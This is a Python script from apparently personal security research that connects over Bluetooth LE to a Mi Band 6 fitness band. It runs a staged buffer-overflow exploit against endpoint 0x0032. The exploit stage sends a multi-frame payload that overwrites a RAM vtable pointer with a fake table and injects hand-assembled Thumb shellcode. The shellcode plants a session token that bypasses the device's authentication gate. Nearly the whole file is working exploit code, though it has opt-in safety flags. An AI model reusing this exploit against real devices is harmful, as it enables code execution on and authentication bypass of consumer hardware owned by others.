"""Live 2021-channel runner for endpoint 0x0032 (token gate opened by auth).

Stages (all require --execute):
  probe   one subcmd 1 frame; expected response body ``02 01``
  count1  subcmd 7 with ``count=1`` (normal, 6 bytes into BUF); exercises the
          multi-frame transaction and the subcmd-7 parser, no CH rewrite
  exec    full subcmd 7 with ``count=162``: rewrites CH+0x120 to a fake gate
          vtable in BUF, whose entry point writes token 0x41 into session slot
          1 and restores CH+0x120; a trigger frame (value 0) executes it, then
          a probe with value 0x41 must be accepted (response ``02 01`` with
          value 0x41) instead of the gate error.  The fake table also carries
          the real ``[+4]`` routine (0x132e5): the handler's own reply path
          calls it, and leaving it zero drops the link.

Only ``exec`` changes RAM outside the command buffer.  No DFU, no flash write,
no product header, no reboot.  The overflow span restores every CH field used
by the dispatcher; the only intentional changes are CH+0x120 (temporarily) and
session slot 1 (which survived the disconnect in practice).

Frame layout: ``03 flags value seed seq [total u32 endpoint u16] data``.
MTU 23 => first frame carries 9 data bytes, continuation frames 15.
"""
from __future__ import annotations

import argparse
import asyncio
import struct
import sys
from pathlib import Path

sys.path.insert(
    0, "/home/ordin/Documents/Default Project/miband6-open/tools/src")

from miband6lab.ble import chunked  # noqa: E402
from miband6lab.ble.dfu_client import DfuClient  # noqa: E402

ADDR = "FF:F2:93:A3:A5:A3"
PATH = "/org/bluez/hci0/dev_FF_F2_93_A3_A5_A3"
KEY_FILE = Path("/home/ordin/Documents/Default Project/miband6-open/authkey.txt")

ENDPOINT = 0x0032
MITM = 23

BUF = 0x2005B84C
CH = 0x2005BAF4
CH_VT = CH + 0x120
FAKE_VT_OFF = 0x240
SHELL_OFF = 0x260
SLOT1_TOKEN = 0x200543AC
REAL_VT = 0x2000DC38
ENTRIES = [0x2000F100, 0x2000F130, 0x2000F1C0, 0x2000F1F0,
           0x2000F230, 0x2000F2D0, 0x2000F300, 0x2000F330]
COUNT = 162


def frame(flags: int, value: int, seed: int, seq: int, total: int,
          endpoint: int, data: bytes) -> bytes:
    f = bytearray([3, flags, value, seed, seq])
    if flags & 1:
        f += struct.pack("<I", total)
        f += struct.pack("<H", endpoint)
    return bytes(f) + data


def split_frames(payload: bytes, value: int, seed: int, mtu: int = MITM
                 ) -> list[bytes]:
    out = []
    off = 0
    seq = 0
    cap_first = mtu - 3 - 11
    cap_cont = mtu - 3 - 5
    total = len(payload)
    while off < total:
        cap = cap_first if seq == 0 else cap_cont
        chunk = payload[off:off + cap]
        off += len(chunk)
        flags = 0x01 if seq == 0 else 0
        if off >= total:
            flags |= 0x06          # final + device ack
        out.append(frame(flags, value, seed, seq, total, ENDPOINT, chunk))
        seq += 1
    return out


def shell_span(count: int) -> bytes:
    """6*count bytes written over BUF; CH restored, fake vtable + shellcode."""
    b = bytearray(6 * count)
    # The span starts at BUF, so it also covers the 20 bytes between the end
    # of BUF (BUF+0x294) and CH.  Restore the boot-time values of those words
    # measured in boot_sram.bin (0x2005bae0..0x2005baf3).
    struct.pack_into("<I", b, 0x294, 0)                 # 0x2005bae0
    struct.pack_into("<I", b, 0x298, 0x2000F2C0)        # 0x2005bae4
    struct.pack_into("<I", b, 0x29C, 0x2000F260)        # 0x2005bae8
    struct.pack_into("<I", b, 0x2A0, 0)                 # 0x2005baec
    struct.pack_into("<I", b, 0x2A4, 0)                 # 0x2005baf0
    struct.pack_into("<I", b, 0x2A8, 1)                 # CH+0x00
    for i, e in enumerate(ENTRIES):
        struct.pack_into("<I", b, 0x2AC + 4 * i, e)     # CH+0x04..+0x20
    struct.pack_into("<H", b, 0x3AC, 8)                 # CH+0x104
    struct.pack_into("<I", b, 0x3B8, 0x2000DC48)        # CH+0x110 stream
    struct.pack_into("<I", b, 0x3C0, 0x2000DD20)        # CH+0x118 queue
    struct.pack_into("<I", b, 0x3C8, BUF + FAKE_VT_OFF)  # CH+0x120
    # Fake table: [0] = gate entry (shellcode), [4] = the real lookup routine
    # 0x132e5 that the response path in 0x518e8 calls.  Without [4] the
    # post-handler notification send calls address 0 and the link drops.
    struct.pack_into("<I", b, FAKE_VT_OFF, BUF + SHELL_OFF | 1)
    struct.pack_into("<I", b, FAKE_VT_OFF + 4, 0x132E5)

    sc = bytearray()
    sc += struct.pack("<H", 0xA205)   # add r2, pc, #20 -> literals at +24
    sc += struct.pack("<H", 0x6811)   # ldr r1,[r2,#0]  slot1 token addr
    sc += struct.pack("<H", 0x6850)   # ldr r0,[r2,#4]  0x41
    sc += struct.pack("<H", 0x6008)   # str r0,[r1]
    sc += struct.pack("<H", 0x6891)   # ldr r1,[r2,#8]  CH+0x120
    sc += struct.pack("<H", 0x68D0)   # ldr r0,[r2,#12] real vtable
    sc += struct.pack("<H", 0x6008)   # str r0,[r1]
    sc += struct.pack("<H", 0x2001)   # movs r0,#1
    sc += struct.pack("<H", 0x4770)   # bx lr
    sc += struct.pack("<H", 0xBF00)   # nop
    sc += struct.pack("<HH", 0xBF00, 0xBF00)
    sc += struct.pack("<IIII", SLOT1_TOKEN, 0x41, CH_VT, REAL_VT)
    b[SHELL_OFF:SHELL_OFF + len(sc)] = sc
    return bytes(b)


def cmd32_payload(count: int, span: bytes | None = None) -> bytes:
    if span is None:
        span = bytes(6 * count)
    p = bytearray([7])
    p += struct.pack("<I", 0x11111111)
    p += struct.pack("<I", 0x22222222)
    p += bytes([0x33])
    p += struct.pack("<I", 4)                  # flags
    p += struct.pack("<HHH", 0x4444, 0x5555, 0x6666)
    p += struct.pack("<H", count)
    p += span
    return bytes(p)


def long_probe_payload(total: int = 994) -> bytes:
    """Subcmd 1 padded to the same total length as the exec payload.

    The handler ignores everything after the subcommand byte, so this is a
    read-only rehearsal of the 67-frame transaction that the exec stage uses.
    994 bytes is exactly ``len(cmd32_payload(COUNT, shell_span(COUNT)))``.
    """
    return bytes([0x01]) + bytes(total - 1)


async def send(client: DfuClient, frames: list[bytes]) -> bool:
    for i, fr in enumerate(frames):
        try:
            await client.client.write_gatt_char(
                chunked.UUID_CHUNKED_WRITE, fr, response=False)
        except Exception as exc:  # noqa: BLE001
            print(f"  write {i}/{len(frames)} failed: {exc}", flush=True)
            return False
        await asyncio.sleep(0.03)
    return True


def dump(frames: list[bytes], label: str) -> None:
    print(f"{label}: {len(frames)} notifications", flush=True)
    for raw in frames:
        print(f"  raw {raw.hex(' ')}", flush=True)
    for tag, body in chunked.decode_frames(frames):
        print(f"  msg tag={tag[0]:02x}{tag[1]:02x} body={body.hex(' ')}",
              flush=True)


async def run(stage: str, wait: float, no_auth: bool = False) -> int:
    key = bytes.fromhex(KEY_FILE.read_text().strip().removeprefix("0x"))
    client = DfuClient(ADDR, key, mtu=MITM, timeout=30.0, auth_mode="new",
                       bluez_path=PATH)
    print(f"connect {ADDR}", flush=True)
    await client.connect()
    try:
        if no_auth:
            # The gate looks up the frame's value byte in the eight session
            # slots.  A successful auth writes token 0; the exploit wrote
            # token 0x41.  Both survived the disconnect on 2026-12-02, so the
            # 0x0032 channel stays usable without a new handshake until the
            # band reboots.  Nothing else on the band is authenticated.
            print("skip auth (using persisted session token)", flush=True)
        else:
            print("auth (new ECDH)", flush=True)
            await client.authenticate()
            print("auth OK", flush=True)
        client.frames.clear()

        if stage == "probe":
            await send(client, split_frames(bytes([0x01]), 0, 0x31))
            await asyncio.sleep(wait)
            dump(list(client.frames), "probe")
            return 0

        if stage == "count1":
            p = cmd32_payload(1)
            frames = split_frames(p, 0, 0x31)
            print(f"count1 payload={len(p)} frames={len(frames)}", flush=True)
            for i, fr in enumerate(frames):
                print(f"  {i}: {fr.hex(' ')}", flush=True)
            if not await send(client, frames):
                return 1
            await asyncio.sleep(wait)
            dump(list(client.frames), "count1")
            return 0

        if stage == "rehearse":
            # 1) 67-frame read-only message with a definite reply.
            p = long_probe_payload()
            frames = split_frames(p, 0, 0x31)
            print(f"rehearse: {len(frames)} frames, subcmd 1, "
                  f"payload={len(p)} (no writes)", flush=True)
            for fr in frames[:2] + frames[-2:]:
                print(f"  {fr.hex(' ')}", flush=True)
            if not await send(client, frames):
                return 1
            await asyncio.sleep(1.5)
            dump(list(client.frames), "long probe")
            got = any(body[:2] == b"\x02\x01"
                      for _tag, body in chunked.decode_frames(client.frames))
            print(f"long probe reply 02 01: {got}", flush=True)
            client.frames.clear()
            if not got:
                print("long multi-frame path failed; stopping", flush=True)
                return 1

            # 2) the real subcmd 7 parser with count=1 (6 zero bytes in BUF).
            p = cmd32_payload(1)
            frames = split_frames(p, 0, 0x33)
            print(f"count1 payload={len(p)} frames={len(frames)}", flush=True)
            for i, fr in enumerate(frames):
                print(f"  {i}: {fr.hex(' ')}", flush=True)
            if not await send(client, frames):
                return 1
            await asyncio.sleep(wait)
            dump(list(client.frames), "count1")
            return 0

        # ---- exec -----------------------------------------------------
        p = cmd32_payload(COUNT, shell_span(COUNT))
        frames = split_frames(p, 0, 0x21)
        print(f"exec payload={len(p)} frames={len(frames)} "
              f"(span count={COUNT})", flush=True)
        print(f"  CH={CH:#x} -> {BUF + FAKE_VT_OFF:#x}, "
              f"shell={BUF + SHELL_OFF | 1:#x}", flush=True)
        for fr in frames[:2] + frames[-2:]:
            print(f"  {fr.hex(' ')}", flush=True)
        print("sending overflow frames", flush=True)
        if not await send(client, frames):
            print("LINK LOST during overflow (no trigger sent)", flush=True)
            return 1
        await asyncio.sleep(0.7)
        dump(list(client.frames), "overflow")
        client.frames.clear()

        trig = split_frames(bytes([0x01]), 0, 0x31)
        print("trigger (value 0) -> fake vtable", flush=True)
        if not await send(client, trig):
            print("LINK LOST before trigger", flush=True)
            return 1
        await asyncio.sleep(0.7)
        dump(list(client.frames), "trigger")
        client.frames.clear()

        probe = split_frames(bytes([0x01]), 0x41, 0x32)
        print("probe (value 0x41) -> must pass the real gate", flush=True)
        if not await send(client, probe):
            print("LINK LOST before probe", flush=True)
            return 1
        await asyncio.sleep(wait)
        dump(list(client.frames), "probe 0x41")
        ok = any(body[:2] == b"\x02\x01"
                 for _tag, body in chunked.decode_frames(client.frames))
        print(f"shared slot token 0x41 gate: {'OPEN' if ok else 'REJECTED'}",
              flush=True)
        return 0 if ok else 1
    finally:
        await client.disconnect()
        print("disconnected", flush=True)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage", choices=("probe", "count1", "rehearse", "exec"),
                    default="probe")
    ap.add_argument("--execute", action="store_true")
    ap.add_argument("--i-understand-ram-write", action="store_true",
                    help="required for --stage exec")
    ap.add_argument("--wait", type=float, default=5.0)
    ap.add_argument("--no-auth", action="store_true",
                    help="skip the 2021 handshake and rely on a session "
                         "token that survived in the band's RAM slots")
    args = ap.parse_args()

    if args.stage == "exec" and not args.i_understand_ram_write:
        print("refusing exec without --i-understand-ram-write")
        return 2
    if not args.execute:
        print(f"dry run: stage {args.stage}; add --execute to run")
        return 0
    return asyncio.run(run(args.stage, args.wait, args.no_auth))


if __name__ == "__main__":
    raise SystemExit(main())
